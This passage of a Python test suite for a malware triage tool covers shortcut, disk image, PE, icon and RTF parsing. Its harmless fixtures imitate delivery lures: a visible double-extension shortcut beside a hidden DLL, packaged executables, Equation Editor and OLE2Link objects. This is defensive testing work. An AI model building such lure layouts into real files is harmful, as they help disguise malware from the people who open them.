    struct.pack_into("<I", item, 4, 12)
    parsed = _items_lnk(fx.lnk_root_item(_INTERNET), bytes(item))
    assert parsed["targets"]["id_list"] == "https://contoso.invalid/a.docx"


def test_a_uri_item_with_no_uri_is_unread():
    from maltriage import fixtures as fx
    item = bytearray(fx.lnk_uri_item("xx", True))
    parsed = _items_lnk(fx.lnk_root_item(_INTERNET), bytes(item))
    assert parsed["unread_items"] == ["61"]
    assert "id_list" not in parsed["targets"]
    assert any("class 0x61" in problem for problem in parsed["problems"])


def test_an_unread_item_is_not_a_gap_when_another_part_names_the_target():
    """v0.7.3 said `came back short` on 622 of 1,290 real shortcuts, most of
    which it had read in full."""
    from maltriage import fixtures as fx
    parsed = lnk_module.parse(build_lnk(
        target="C:\\Windows\\System32\\notepad.exe",
        id_items=fx.lnk_id_list(fx.lnk_root_item(_INTERNET), fx.lnk_uri_item("xx", True))))
    assert parsed["unread_items"] == ["61"]
    assert parsed["targets"]["link_info"] == "C:\\Windows\\System32\\notepad.exe"
    assert parsed["problems"] == []


def test_files_under_the_users_folder_are_read_through_their_delegate_items():
    from maltriage import fixtures as fx
    parsed = _items_lnk(fx.lnk_root_item(_USERS_FILES),
                        fx.lnk_delegate_item("Documents", False),
                        fx.lnk_delegate_item("Quarterly Report 2026.docx", True))
    assert parsed["targets"]["id_list"] == "%USERPROFILE%\\Documents\\Quarterly Report 2026.docx"
    assert parsed["problems"] == []


def test_a_delegate_items_long_name_is_found_by_its_signature_without_the_pointer():
    from maltriage import fixtures as fx
    item = bytearray(fx.lnk_delegate_item("Quarterly Report 2026.docx", True))
    item[-2:] = b"\x00\x00"
    parsed = _items_lnk(fx.lnk_root_item(_USERS_FILES), bytes(item))
    assert parsed["targets"]["id_list"] == "%USERPROFILE%\\Quarterly Report 2026.docx"


def test_a_delegate_item_that_does_not_wrap_a_file_entry_is_unread():
    from maltriage import fixtures as fx
    item = bytearray(fx.lnk_delegate_item("Documents", False))
    item[12] = 0x01
    parsed = _items_lnk(fx.lnk_root_item(_USERS_FILES), bytes(item))
    assert parsed["unread_items"] == ["74"]


def test_an_unknown_root_folder_is_written_as_a_parsing_name():
    from maltriage import fixtures as fx
    control_panel = struct.pack("<H", 8) + bytes([0x01, 0, 0, 0, 0, 0])
    parsed = _items_lnk(fx.lnk_root_item("21ec2020-3aea-1069-a2dd-08002b30309d"), control_panel)
    assert parsed["targets"]["id_list"] == "::{21EC2020-3AEA-1069-A2DD-08002B30309D}"
    assert parsed["unread_items"] == ["01"]
    # The root is where the path starts, not where it ends.
    assert any("class 0x01" in problem for problem in parsed["problems"])


def test_a_volume_known_only_by_its_guid_is_unread():
    """A phone or other portable device: a volume item with no name flag
    and a GUID where the drive letter would be."""
    from maltriage import fixtures as fx
    volume = struct.pack("<H", 22) + bytes([0x2E, 0]) + b"\x22" * 18
    parsed = _items_lnk(fx.lnk_root_item("20d04fe0-3aea-1069-a2d8-08002b30309d"), volume)
    assert parsed["unread_items"] == ["2e"]
    assert "id_list" not in parsed["targets"]
    assert parsed["problems"]


def test_the_unread_items_reach_the_report(write):
    from maltriage import fixtures as fx
    path = write("a.lnk", build_lnk(id_items=fx.lnk_id_list(fx.lnk_root_item(_INTERNET),
                                                            fx.lnk_uri_item("xx", True))))
    assert analyse(path).data["lnk"]["unread_items"] == ["61"]


@pytest.mark.parametrize("text, mutex", [
    ("C:\\Users\\a\\AppData\\Local\\Temp\\x.tmp", False),
    ("%LOCALAPPDATA%/Local\\Programs", False),
    ("Local\\SomeAppSingleInstance", True),
    ("name=Global\\SomeMutexName", True),
])
def test_a_mutex_is_not_read_out_of_a_path(write, text, mutex):
    data = _strings(write("a.bin", b"\x00" * 16 + text.encode() + b"\x00" * 16))
    assert bool(data.get("mutexes")) is mutex



def test_a_root_folder_starts_the_path_wherever_it_appears():
    from maltriage import fixtures as fx
    volume = struct.pack("<H", 25) + bytes([0x2F]) + b"C:\\" + b"\x00" * 19
    parsed = _items_lnk(volume, fx.lnk_root_item(_USERS_FILES), fx.lnk_delegate_item("a.txt", True))
    assert parsed["targets"]["id_list"] == "%USERPROFILE%\\a.txt"


def test_a_uri_is_the_whole_target_whatever_came_before_it():
    from maltriage import fixtures as fx
    parsed = _items_lnk(fx.lnk_root_item(_USERS_FILES),
                        fx.lnk_uri_item("https://contoso.invalid/a.docx", True))
    assert parsed["targets"]["id_list"] == "https://contoso.invalid/a.docx"


@pytest.mark.parametrize("unicode", [True, False])
def test_the_uri_after_the_data_block_wins_over_one_inside_it(unicode):
    """The data block can hold strings of its own (an FTP host, a user
    name). The URI is the one after it."""
    from maltriage import fixtures as fx
    decoy = ("ftp://decoy.invalid/".encode("utf-16-le") if unicode
             else b"ftp://decoy.invalid/") + b"\x00\x00"
    parsed = _items_lnk(fx.lnk_root_item(_INTERNET),
                        fx.lnk_uri_item("https://contoso.invalid/a.docx", unicode, b"\x01" * 8 + decoy))
    assert parsed["targets"]["id_list"] == "https://contoso.invalid/a.docx"


def test_a_delegate_items_own_pointer_beats_a_signature_in_its_guids():
    """The two GUIDs are 32 arbitrary bytes, and nothing stops them
    holding the extension block's signature."""
    from maltriage import fixtures as fx
    item = bytearray(fx.lnk_delegate_item("Quarterly Report 2026.docx", True))
    guids = item.index(b"\x11" * 32)
    item[guids + 4:guids + 8] = struct.pack("<I", 0xBEEF0004)
    parsed = _items_lnk(fx.lnk_root_item(_USERS_FILES), bytes(item))
    assert parsed["targets"]["id_list"] == "%USERPROFILE%\\Quarterly Report 2026.docx"


def test_a_volume_name_is_read_from_its_twenty_bytes_only():
    volume = struct.pack("<H", 40) + bytes([0x2F]) + b"C:\\" + b"A" * 34 + b"\x00"
    parsed = _items_lnk(volume)
    assert parsed["targets"]["id_list"] == "C:\\" + "A" * 17



def test_a_real_uri_item_has_a_four_byte_size_and_the_uri_at_eight():
    """Measured on 588 URI items from one machine's Recent folder: the size
    was zero in every one and the URI began at offset 8. v0.7.4 read a two
    byte size and looked at 6, and only its search by scheme found them."""
    uri = "ms-photos:viewer?fileName=x".encode("utf-16-le") + b"\x00\x00"
    body = bytes([0x61, 0x80]) + b"\x00\x00\x00\x00" + uri + b"\x00\x00"
    item = struct.pack("<H", len(body) + 2) + body
    assert lnk_module._uri(item) == "ms-photos:viewer?fileName=x"
    assert lnk_module._wstring(item, 8) == "ms-photos:viewer?fileName=x"


# Disk images (v0.7.5). Every image here is built by `build_iso` or
# `build_fat` from harmless bytes; a `.lnk` member is a shortcut to notepad.

_LURE = [("Invoice November.pdf.lnk", build_lnk(), False),
         ("lib/payload.dll", b"\x00" * 5000, True),
         ("readme.txt", b"hello", False)]


def _image_keys(report):
    return {f["key"]: f for f in report.findings
            if f["key"].startswith(("disk_", "archive_"))}


@pytest.mark.parametrize("builder, family", [(build_iso, "iso"), (build_fat, "fat")])
def test_a_disk_image_is_opened_and_its_members_analysed(write, builder, family):
    report = analyse(write("a.img", builder(_LURE)))
    assert report.data["filetype"]["family"] == family
    archive = report.data["archive"]
    assert sorted(e["name"] for e in archive["entries"]) == sorted(n for n, _, _ in _LURE)
    assert [e["hidden"] for e in archive["entries"] if e["name"].endswith(".dll")] == [True]
    shortcut = [c for c in report.children if c.data.get("lnk")]
    assert len(shortcut) == 1 and shortcut[0].data["lnk"]["targets"]["link_info"].endswith("notepad.exe")


@pytest.mark.parametrize("builder", [build_iso, build_fat])
def test_a_shortcut_on_show_with_the_rest_hidden_is_a_lure(write, builder):
    report = analyse(write("a.iso", builder(_LURE)))
    finding = _image_keys(report)["disk_image_lure"]
    assert finding["severity"] == "medium" and at_gate(report, "medium")


@pytest.mark.parametrize("builder", [build_iso, build_fat])
def test_hidden_files_without_a_shortcut_are_low(write, builder):
    files = [("setup.exe", b"MZ" + b"\x00" * 100, False), ("data.bin", b"\x01" * 100, True)]
    keys = _image_keys(analyse(write("a.iso", builder(files))))
    assert keys["disk_hidden_files"]["severity"] == "low" and "disk_image_lure" not in keys


@pytest.mark.parametrize("builder", [build_iso, build_fat])
def test_a_shortcut_with_nothing_hidden_is_not_a_lure(write, builder):
    files = [("Start Here.lnk", build_lnk(), False), ("app.exe", b"MZ" + b"\x00" * 100, False)]
    keys = _image_keys(analyse(write("a.iso", builder(files))))
    assert "disk_image_lure" not in keys and "disk_hidden_files" not in keys


def test_a_hidden_shortcut_is_not_the_visible_lure(write):
    files = [("a.lnk", build_lnk(), True), ("b.txt", b"x", False)]
    keys = _image_keys(analyse(write("a.iso", build_iso(files))))
    assert "disk_image_lure" not in keys and "disk_hidden_files" in keys


def test_an_iso_without_joliet_is_read_by_its_plain_names(write):
    report = analyse(write("a.iso", build_iso([("readme.txt", b"hello", False)], joliet=False)))
    assert [e["name"] for e in report.data["archive"]["entries"]] == ["README.TXT"]


def test_an_iso_is_identified_whatever_the_header_size(write):
    """Its mark is at 32 KiB; the pipeline reads as far as the furthest
    signature whatever `header_bytes` says."""
    path = write("a.bin", build_iso(_LURE))
    report = analyse(path, config={**DEFAULT_CONFIG, "header_bytes": 64})
    assert report.data["filetype"]["family"] == "iso"
    assert extractors_module.FileTypeExtractor  # still the one doing it
    from maltriage.filetype import signature_reach
    assert signature_reach(DEFAULT_CONFIG) == 32769 + 5


def test_a_signature_cannot_make_the_header_enormous():
    from maltriage.filetype import signature_reach
    config = {**DEFAULT_CONFIG, "signatures": [[10 ** 12, "00", "x", "x"]]}
    assert signature_reach(config) == 1 << 20


def test_a_pe_wearing_an_iso_mark_is_still_a_pe(write):
    """First match wins, and the PE's signature comes before the ISO's, so a
    polyglot cannot turn the PE parser off by putting CD001 at 32 KiB."""
    body = bytearray(build_pe())
    body += b"\x00" * max(0, 32774 - len(body))
    body[32769:32774] = b"CD001"
    assert analyse(write("a.exe", bytes(body))).data["filetype"]["family"] == "pe"


@pytest.mark.parametrize("magic, offset, family", [
    (b"conectix", 0, "vhd"), (b"vhdxfile", 0, "vhdx"), (b"BEA01", 32769, "udf")])
def test_images_that_are_recognised_but_not_opened_say_why(write, magic, offset, family):
    body = bytearray(40000)
    body[offset:offset + len(magic)] = magic
    report = analyse(write("a.bin", bytes(body)))
    assert report.data["filetype"]["family"] == family
    errors = report.data["archive"]["parse_errors"]
    assert any("recognised but not opened" in e for e in errors)


def test_an_image_inside_a_zip_is_opened(write):
    report = analyse(write("a.zip", _zip_bytes([("invoice.iso", build_iso(_LURE))])))
    assert at_gate(report, "medium")
    assert report.children[0].data["filetype"]["family"] == "iso"


def test_a_hot_window_in_an_image_is_its_members_finding(write):
    """A member's bytes are analysed as the member. The image saying it
    again at medium is the same window counted twice."""
    files = [("a.bin", os.urandom(40000), False), ("b.txt", b"\x00" * 200000, False)]
    report = analyse(write("a.iso", build_iso(files)))
    hot = [f for f in report.findings if f["key"] == "entropy_hotspot"]
    assert hot and hot[0]["severity"] == "low"
    child = [c for c in report.children if c.filename == "a.bin"][0]
    assert any(f["key"] == "high_file_entropy" for f in child.findings)


def test_the_extent_reader_cannot_leave_its_extents_or_the_image():
    image = io.BytesIO(b"A" * 100 + b"B" * 100)
    reader = disk_module.ExtentReader(image, [(90, 20), (150, 500), (1000, 10)], 200)
    assert reader.read() == b"A" * 10 + b"B" * 10 + b"B" * 50
    reader.close()
    assert not image.closed


def _members(kind, data):
    problems = []
    handle = io.BytesIO(data)
    found = list(disk_module.READERS[kind](
        lambda o, n: (handle.seek(o), handle.read(n))[1], len(data), problems))
    return found, problems


def test_an_iso_directory_that_contains_itself_is_read_once():
    image = bytearray(build_iso([("d/a.txt", b"x", False)], joliet=False))
    # The subdirectory's record in the root points back at the root.
    root_lba = struct.unpack_from("<I", image, 16 * 2048 + 156 + 2)[0]
    at = root_lba * 2048
    first = image[at]
    second = image[at + first]
    third = at + first + second
    struct.pack_into("<I", image, third + 2, root_lba)
    struct.pack_into(">I", image, third + 6, root_lba)
    found, problems = _members("iso", bytes(image))
    assert any("appears twice" in p for p in problems)


def test_a_fat_chain_that_loops_is_followed_once():
    image = bytearray(build_fat([("a.bin", b"\x01" * 2000, False)]))
    # a.bin starts at cluster 2 and takes four; point its last back at its first.
    table, cluster, value = 512, 5, 2
    at = table + cluster + cluster // 2
    pair = struct.unpack_from("<H", image, at)[0]
    pair = (pair & 0x000F) | (value << 4) if cluster & 1 else (pair & 0xF000) | value
    struct.pack_into("<H", image, at, pair)
    # Ask for more than the chain holds so the loop is reached.
    entry = bytes(image).index(b"F00001~1BIN")
    struct.pack_into("<I", image, entry + 28, 100000)
    found, problems = _members("fat", bytes(image))
    assert any("loops" in p for p in problems)
    assert any("ends before its size" in p for p in problems)


def test_a_boot_sector_that_is_not_fat_is_said_and_not_walked():
    found, problems = _members("fat", b"\x00" * 54 + b"FAT12   " + b"\x00" * 2000)
    assert found == [] and any("not a FAT volume" in p for p in problems)


@pytest.mark.parametrize("builder, kind", [(build_iso, "iso"), (build_fat, "fat")])
def test_every_truncation_and_mutation_of_an_image_is_read_without_raising(builder, kind):
    whole = builder(_LURE)
    rng = random.Random(11)
    started = time.perf_counter()
    for end in list(range(0, len(whole), 4099)) + [len(whole) - 1]:
        _members(kind, whole[:end])
    hot = [i for i in range(len(whole)) if whole[i]][:4000]
    for _ in range(1500):
        data = bytearray(whole)
        for _ in range(rng.randint(1, 6)):
            at = rng.choice(hot) if rng.random() < 0.8 else rng.randrange(len(data))
            data[at] = rng.randrange(256)
        found, _ = _members(kind, bytes(data))
        for member in found:
            disk_module.ExtentReader(io.BytesIO(bytes(data)), member.extents, len(data)).read(1 << 16)
    assert time.perf_counter() - started < 60


def test_a_pycdlib_image_is_read_like_windows_reads_it():
    """An independent writer, where it is installed: pycdlib writes Joliet
    and sets the existence flag the way Windows reads it."""
    pycdlib = pytest.importorskip("pycdlib")
    iso = pycdlib.PyCdlib()
    iso.new(joliet=3)
    shortcut, payload = build_lnk(), b"\x00" * 3000
    iso.add_fp(io.BytesIO(shortcut), len(shortcut), "/INVOICE.LNK;1",
               joliet_path="/Invoice November.pdf.lnk")
    iso.add_fp(io.BytesIO(payload), len(payload), "/PAYLOAD.DLL;1", joliet_path="/payload.dll")
    iso.set_hidden(iso_path="/PAYLOAD.DLL;1")
    iso.set_hidden(joliet_path="/payload.dll")
    out = io.BytesIO()
    iso.write_fp(out)
    iso.close()
    found, problems = _members("iso", out.getvalue())
    assert problems == []
    assert {(m.name, m.hidden) for m in found} == {("Invoice November.pdf.lnk", False),
                                                   ("payload.dll", True)}



def test_a_plain_iso_name_with_no_extension_loses_its_trailing_dot():
    found, _ = _members("iso", build_iso([("README", b"x", False)], joliet=False))
    assert [m.name for m in found] == ["README"]


@pytest.mark.parametrize("joliet", [True, False])
def test_a_directory_longer_than_a_sector_is_read_past_its_padding(joliet):
    """Records never cross a sector, so the end of one is padding and the
    next record starts the next sector."""
    files = [(f"file number {i:03d} with a long name.txt", b"x", False) for i in range(80)]
    found, problems = _members("iso", build_iso(files, joliet=joliet))
    assert len(found) == 80 and problems == []


def test_long_name_entries_whose_checksum_does_not_match_are_ignored():
    """An orphaned long name, left behind when a short-name-only tool
    renamed the file, belongs to nothing; the 8.3 name is the name."""
    image = bytearray(build_fat([("a long file name.txt", b"x", False)]))
    root = 512 * 19
    assert image[root + 11] == 0x0F
    image[root + 13] ^= 0xFF
    found, _ = _members("fat", bytes(image))
    assert [m.name for m in found] == ["F00001~1.TXT"]


def test_fat_short_names_follow_the_lower_case_flags():
    entry = b"README  TXT" + bytes([0x20, 0x18]) + b"\x00" * 19
    assert disk_module._short_name(entry) == "readme.txt"
    assert disk_module._short_name(entry[:12] + b"\x08" + entry[13:]) == "readme.TXT"
    assert disk_module._short_name(entry[:12] + b"\x00" + entry[13:]) == "README.TXT"


def test_a_contiguous_fat_file_is_one_extent():
    found, _ = _members("fat", build_fat([("a.bin", b"\x01" * 3000, False)]))
    assert len(found[0].extents) == 1 and found[0].extents[0][1] == 3000


def test_the_extent_reader_stops_at_the_image_size_it_was_given():
    handle = io.BytesIO(b"A" * 300)
    assert len(disk_module.ExtentReader(handle, [(150, 100)], 200).read()) == 50


# v0.7.6: what four real disk images showed.

def test_an_oversized_member_is_analysed_up_to_the_limit_and_the_walk_goes_on(write):
    """Installer media always has one large file. Until v0.7.6 it stopped
    the walk, and the members after it were never analysed."""
    files = [("big.bin", b"\x01" * 20_000, False), ("after.lnk", build_lnk(), False),
             ("z.txt", b"x", False)]
    report = analyse(write("a.iso", build_iso(files)),
                     config={**DEFAULT_CONFIG, "archive_max_member_bytes": 4096})
    archive = report.data["archive"]
    assert archive["truncated"] is False
    assert sorted(e["name"] for e in archive["entries"]) == ["after.lnk", "big.bin", "z.txt"]
    assert [e["bytes_staged"] for e in archive["entries"] if e["name"] == "big.bin"] == [4096]
    assert any("larger than archive_max_member_bytes (4096)" in n for n in archive["parse_errors"])
    assert len(report.children) == 3


def test_an_oversized_zip_member_no_longer_stops_the_walk_either(write):
    body = _zip_bytes([("big.bin", b"\x00" * 200_000), ("small.txt", b"hi")])
    report = analyse(write("a.zip", body),
                     config={**DEFAULT_CONFIG, "archive_max_member_bytes": 4096})
    assert {e["name"] for e in report.data["archive"]["entries"]} == {"big.bin", "small.txt"}
    assert report.data["archive"]["truncated"] is False


def test_the_total_budget_still_stops_the_walk(write):
    files = [(f"m{i}.bin", bytes([i]) * 3000, False) for i in range(5)]
    report = analyse(write("a.iso", build_iso(files)),
                     config={**DEFAULT_CONFIG, "archive_max_total_bytes": 7000})
    archive = report.data["archive"]
    assert archive["truncated"] is True
    assert any("total byte limit" in n for n in archive["parse_errors"])


def test_the_macro_caveat_is_said_only_of_a_zip(write):
    files = [(f"m{i}.bin", bytes([i]) * 3000, False) for i in range(5)]
    notes = analyse(write("a.iso", build_iso(files)),
                    config={**DEFAULT_CONFIG, "archive_max_total_bytes": 7000}).data["archive"]["parse_errors"]
    assert not any("macro project" in n for n in notes)
    body = _zip_bytes([(f"m{i}.bin", bytes([i]) * 3000) for i in range(5)])
    notes = analyse(write("a.zip", body),
                    config={**DEFAULT_CONFIG, "archive_max_total_bytes": 7000}).data["archive"]["parse_errors"]
    assert any("macro project" in n for n in notes)


def _match(offsets, severity="medium", meta=None):
    return {"rule": "r", "severity": severity, "meta": meta or {},
            "strings": [{"identifier": "$a", "offsets": offsets}]}


def test_a_match_wholly_inside_analysed_members_is_theirs():
    from maltriage import rules as rules_module
    match = _match([100, 150])
    rules_module._place(match, {"member_extents": [(90, 100)]})
    assert match["severity"] == "low" and match["inside_members"] is True


def test_a_match_with_any_offset_outside_every_member_keeps_its_severity():
    """A PE in an image's free space belongs to no member, and no member's
    report will say it."""
    from maltriage import rules as rules_module
    match = _match([100, 5000])
    rules_module._place(match, {"member_extents": [(90, 100)]})
    assert match["severity"] == "medium" and "inside_members" not in match


def test_a_rule_says_which_kinds_of_file_it_expects_its_match_in():
    from maltriage import rules as rules_module
    match = _match([10], meta={"expected_in": "msi, cab"})
    rules_module._place(match, {"ole_kind": "msi"})
    assert match["severity"] == "low" and match["expected_in"] == "msi"
    other = _match([10], meta={"expected_in": "msi"})
    rules_module._place(other, {"ole_kind": "word"})
    assert other["severity"] == "medium"


def test_lowering_never_raises_a_match():
    from maltriage import rules as rules_module
    match = _match([100], severity="info")
    rules_module._place(match, {"member_extents": [(0, 1000)]})
    assert match["severity"] == "info"


@needs_yara
def test_a_pe_inside_an_image_member_is_the_members_finding(write):
    pe = build_pe()
    report = analyse(write("a.iso", build_iso([("app.exe", pe, False), ("b.txt", b"x", False)])))
    image = [f for f in report.findings if f["key"] == "yara_match"
             and f["discriminator"] == "embedded_pe_header"]
    assert image and image[0]["severity"] == "low"
    assert "inside members" in image[0]["detail"]


@needs_yara
def test_a_pe_in_an_images_free_space_is_still_medium(write):
    image = bytearray(build_iso([("b.txt", b"x", False)]))
    image += b"\x00" * 2048 + build_pe()
    report = analyse(write("a.iso", bytes(image)))
    found = [f for f in report.findings if f["key"] == "yara_match"
             and f["discriminator"] == "embedded_pe_header"]
    assert found and found[0]["severity"] == "medium"


@needs_yara
def test_a_pe_inside_an_msi_is_the_installer_working(write):
    clsid = bytes.fromhex("84100c0000000000c000000000000046")
    blob, _ = _cfb({"Binary.CustomAction": build_pe() + b"\x00" * 600}, root_clsid=clsid)
    report = analyse(write("setup.msi", blob))
    found = [f for f in report.findings if f["key"] == "yara_match"
             and f["discriminator"] == "embedded_pe_header"]
    assert found and found[0]["severity"] == "low" and "expected in an msi" in found[0]["detail"]
    word, _ = _cfb({"WordDocument": build_pe() + b"\x00" * 600})
    found = [f for f in analyse(write("a.doc", word)).findings if f["key"] == "yara_match"
             and f["discriminator"] == "embedded_pe_header"]
    assert found and found[0]["severity"] == "medium"


@needs_yara
def test_a_yara_findings_first_offset_is_the_first_offset(write):
    report = analyse(write("a.pdf", _carrier(build_pe())))
    finding = [f for f in report.findings if f["key"] == "yara_match"][0]
    first = [e["value"] for e in finding["evidence"] if e["name"] == "first_offset"][0]
    assert isinstance(first, int)


@needs_yara
def test_a_pe_inside_a_tar_member_is_the_members_finding(write):
    buffer = io.BytesIO()
    with tarfile.TarFile(fileobj=buffer, mode="w") as archive:
        pe = build_pe()
        info = tarfile.TarInfo("app.exe")
        info.size = len(pe)
        archive.addfile(info, io.BytesIO(pe))
    report = analyse(write("a.tar", buffer.getvalue()))
    found = [f for f in report.findings if f["key"] == "yara_match"
             and f["discriminator"] == "embedded_pe_header"]
    assert found and found[0]["severity"] == "low"


# v0.7.7: what the unrecognised members of four real disk images were. Two
# icons (`00 00 01 00`) and a compiled help file (`ITSF`).

def _png_frame(size=6000):
    return b"\x89PNG\r\n\x1a\n" + os.urandom(size)


def _bitmap_frame(size=40000):
    return b"\x28\x00\x00\x00" + b"\x00\x11" * (size // 2)


def _hotspot(report):
    return [f for f in report.findings if f["key"] == "entropy_hotspot"]


def test_an_icon_is_identified_by_its_directory(write):
    report = analyse(write("autorun.ico", build_ico([_bitmap_frame(), _png_frame()])))
    assert report.data["filetype"]["family"] == "ico"


@pytest.mark.parametrize("body", [
    b"\x00\x00\x01\x00" + b"\x00" * 200,
    struct.pack("<HHH", 0, 1, 1) + struct.pack("<BBBBHHII", 1, 1, 0, 0, 1, 32, 10, 9999) + b"\x00" * 50,
    struct.pack("<HHH", 0, 1, 1) + struct.pack("<BBBBHHII", 1, 1, 0, 7, 1, 32, 10, 22) + b"\x00" * 50,
    struct.pack("<HHH", 0, 1, 1) + struct.pack("<BBBBHHII", 1, 1, 0, 0, 1, 32, 10, 2) + b"\x00" * 50,
])
def test_four_bytes_of_icon_magic_are_not_an_icon(write, body):
    """No frames, a frame past the end, a reserved byte set, a frame inside
    the directory: each starts like an icon and is not one."""
    assert analyse(write("a.bin", body)).data["filetype"]["family"] == "unknown"


def test_a_hot_png_frame_in_an_icon_is_the_frame(write):
    report = analyse(write("autorun.ico", build_ico([_bitmap_frame(), _png_frame()])))
    hot = _hotspot(report)
    assert hot and hot[0]["severity"] == "low" and "image frame" in hot[0]["detail"]
    assert report.data["entropy"]["hot_outside_format_regions"] == 0


def test_hot_bytes_after_an_icons_frames_are_still_a_hotspot(write):
    """The directory says where the images are. What is past them is no
    image's."""
    report = analyse(write("a.ico", build_ico([_bitmap_frame()], trailing=os.urandom(8000))))
    hot = _hotspot(report)
    assert hot and hot[0]["severity"] == "medium"
    assert report.data["entropy"]["hot_outside_format_regions"] > 0


def test_a_file_with_no_declared_regions_says_none(write):
    report = analyse(write("a.bin", b"\x00" * 40000 + os.urandom(20000) + b"\x00" * 40000),
                     config={**DEFAULT_CONFIG, "entropy_hotspot_unknown_mode": "medium"})
    assert report.data["entropy"]["hot_outside_format_regions"] is None
    assert _hotspot(report)[0]["severity"] == "medium"


def test_adjacent_frames_count_as_one_region():
    from maltriage import entropy_scan
    assert entropy_scan._merged([(100, 50), (150, 50), (300, 10)]) == [(100, 200), (300, 310)]


def test_a_compiled_help_file_is_identified(write):
    body = b"ITSF" + struct.pack("<I", 3) + b"\x00" * 200
    assert analyse(write("help.chm", body)).data["filetype"]["family"] == "chm"
    other = b"ITSF" + struct.pack("<I", 2) + b"\x00" * 200
    assert analyse(write("x.bin", other)).data["filetype"]["family"] == "unknown"


def test_regions_line_up_with_the_file_across_a_cut_out_span():
    """With a span excluded, window positions past it are short by its
    length. Until v0.7.14 the regions were dropped instead, which made them
    unusable on every signed program; now each window is mapped back."""
    extractor = EntropyExtractor()
    extractor.begin(Path("x"), {"size": 100000, "signature_range": (1000, 500),
                                "format_regions": [(0, 50000)]}, DEFAULT_CONFIG)
    assert extractor._regions == [(0, 50000)]
    assert extractor._in_file(0, 800) == [(0, 800)]
    assert extractor._in_file(900, 200) == [(900, 1000), (1500, 1600)]
    assert extractor._in_file(1000, 300) == [(1500, 1800)]


# v0.7.8: what held 2,000 Program Files binaries at the gate.

def _pe_keys(report):
    return {f["key"]: f for f in report.findings}


def test_the_packer_and_standard_section_lists_share_no_name():
    """`.edata` was in both until v0.7.8, and the packer list is the one the
    finding reads, so every export section was a packer at medium."""
    packers = {n.lower() for n in DEFAULT_CONFIG["pe_packer_sections"]}
    standard = {n.lower() for n in DEFAULT_CONFIG["pe_standard_sections"]}
    assert packers & standard == set()


def test_an_export_section_is_not_a_packer(write):
    pe = build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 0x180),
                            (".edata", SECTION_RDATA, b"\x00" * 0x80)])
    keys = _pe_keys(analyse(write("a.dll", pe)))
    assert "known_packer_section" not in keys and "nonstandard_section_name" not in keys


def test_a_data_section_holding_its_bss_is_not_an_unpacking_stub(write):
    """Microsoft's linker folds `.bss` into `.data`, so its virtual size is
    the variables it zeroes. 137 of 145 swollen sections on Program Files."""
    pe = build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 0x180),
                            (".data", SECTION_DATA, b"\x01" * 0x200, 0x8000)])
    assert "virtual_size_mismatch" not in _pe_keys(analyse(write("a.exe", pe)))


@needs_pefile
def test_a_code_section_that_swells_in_memory_is_still_the_stub(write):
    pe = build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 0x200, 0x8000)])
    assert _pe_keys(analyse(write("a.exe", pe)))["virtual_size_mismatch"]["severity"] == "medium"


@needs_pefile
def test_a_net_assembly_without_imports_is_managed_not_packed(write):
    """.NET Core assemblies have no import table and, as DLLs, no entry
    point; they were the `no_imports` hits on Program Files."""
    pe = build_pe(clr="valid", entry_point=0, characteristics=0x2102)
    report = analyse(write("a.dll", pe))
    keys = _pe_keys(report)
    assert report.data["pe"]["managed"] is True
    assert "no_imports" not in keys and keys["managed_assembly"]["severity"] == "info"


@needs_pefile
@pytest.mark.parametrize("shape", ["no_metadata", "bad_size"])
def test_a_clr_directory_alone_does_not_buy_a_native_file_out(write, shape):
    pe = build_pe(clr=shape, entry_point=0, characteristics=0x2102)
    report = analyse(write("a.dll", pe))
    assert report.data["pe"]["managed"] is False
    assert "no_imports" in _pe_keys(report)


@needs_pefile
def test_a_section_declared_as_code_counts_even_if_not_marked_executable(write):
    """A stub can flip a section's protection at runtime; what the section
    says it holds is code, and that is where code is unpacked to."""
    pe = build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 0x180),
                            (".pk", 0x40000020, b"\x00" * 0x200, 0x8000)])
    assert "virtual_size_mismatch" in _pe_keys(analyse(write("a.exe", pe)))


# v0.7.9: objects embedded in RTF. Every object here is built from harmless
# bytes: the "executables" are `build_pe()`, the Equation object is an empty
# compound file with the editor's class id, and nothing runs anything.

from maltriage.fixtures import build_rtf, ole1_object, package_native
from maltriage import rtf as rtf_module

_EQUATION_CLSID = bytes.fromhex("02ce020000000000c000000000000046")


def _equation(class_name="Equation.3", clsid=_EQUATION_CLSID):
    native, _ = _cfb({"Equation Native": b"\x1c\x00" + b"\x00" * 600}, root_clsid=clsid)
    return (class_name, ole1_object(class_name, native))


def _package(label, data=b"hello"):
    return ("Package", ole1_object("Package", package_native(label, data)))


def _rtf_keys(report):
    return {f["key"]: f for f in report.findings if f["key"].startswith("rtf_")}


def test_a_packaged_executable_is_staged_analysed_and_at_the_gate(write):
    report = analyse(write("a.rtf", build_rtf([_package("invoice.pdf.exe", build_pe())])))
    keys = _rtf_keys(report)
    assert keys["rtf_embedded_executable"]["severity"] == "medium"
    assert report.data["archive"]["rtf"]["objects"][0]["package_name"] == "invoice.pdf.exe"
    child = report.children[0]
    assert child.filename == "invoice.pdf.exe" and child.data["filetype"]["family"] == "pe"


def test_an_equation_editor_object_is_at_the_gate(write):
    report = analyse(write("a.rtf", build_rtf([_equation()])))
    assert _rtf_keys(report)["rtf_equation_object"]["severity"] == "medium"
    assert report.children[0].data["filetype"]["family"] == "ole"


def test_an_equation_object_is_known_by_its_class_id_whatever_it_is_called(write):
    """Lures rename the class; the compound file inside still says what it is."""
    doc = build_rtf([_equation(class_name="Xq.1")], rtf_class=False)
    assert "rtf_equation_object" in _rtf_keys(analyse(write("a.rtf", doc)))


def test_an_ole2link_object_is_at_the_gate(write):
    native, _ = _cfb({"\x01Ole": b"\x01\x00\x00\x02" + b"\x00" * 100})
    report = analyse(write("a.rtf", build_rtf([("OLE2Link", ole1_object("OLE2Link", native))])))
    assert _rtf_keys(report)["rtf_ole2link_object"]["severity"] == "medium"


def test_an_embedded_spreadsheet_is_an_object_and_nothing_more(write):
    native, _ = _cfb({"Workbook": b"\x09\x08" + b"\x00" * 600})
    report = analyse(write("a.rtf", build_rtf([("Excel.Sheet.8", ole1_object("Excel.Sheet.8", native))])))
    keys = _rtf_keys(report)
    assert set(keys) == {"rtf_embedded_object"} and keys["rtf_embedded_object"]["severity"] == "low"
    assert not at_gate(report, "medium")


def test_a_packaged_text_file_is_low(write):
    keys = _rtf_keys(analyse(write("a.rtf", build_rtf([_package("notes.txt")]))))
    assert set(keys) == {"rtf_embedded_object"}


